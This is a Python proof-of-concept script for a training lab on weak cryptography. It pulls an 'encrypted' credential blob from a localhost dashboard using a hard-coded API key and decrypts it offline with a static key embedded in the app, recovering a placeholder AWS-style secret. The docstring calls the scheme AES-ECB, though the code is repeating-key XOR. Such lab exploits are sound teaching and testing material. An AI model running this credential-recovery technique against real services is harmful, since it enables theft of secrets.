#!/usr/bin/env python3
"""PoC A02: Cryptographic failures - AES-ECB credential blob and hard-coded key.

Fetches the "encrypted" vault blob, shows the repeated-block ECB signature,
then decrypts it offline using the key baked into lab/dashboard/app.py.
"""

from __future__ import annotations

import json
import urllib.request

BASE = "http://127.0.0.1:8080"
# VULN(A02): the key ships inside the dashboard image source.
KEY = b"deploydash-static-key!!"


def main() -> None:
    req = urllib.request.Request(
        f"{BASE}/api/vault", headers={"X-API-Key": "lead-bob-key-9121"}
    )
    with urllib.request.urlopen(req, timeout=5) as resp:
        blob = json.load(resp)["blob"]
    print(f"ciphertext: {blob}")
    raw = bytes.fromhex(blob)
    blocks = [raw[i : i + 8] for i in range(0, len(raw), 8)]
    print(f"distinct 8-byte blocks: {len(set(blocks))}/{len(blocks)} (ECB leaks equality)")

    # The vault XORs every 8-byte block against the same key half (ECB-style,
    # no chaining, no second key half), so one repeating 8-byte key decrypts
    # the whole blob once the key is known.
    plain = bytes(b ^ KEY[i % 8] for i, b in enumerate(raw))
    print(f"decrypted credential: {plain.decode(errors='replace')!r}")
    assert b"AKIA-FAKE" in plain, "credential not recovered - PoC failed"
    print("PoC A02: credential recovered from ECB blob: SUCCESS")


if __name__ == "__main__":
    main()
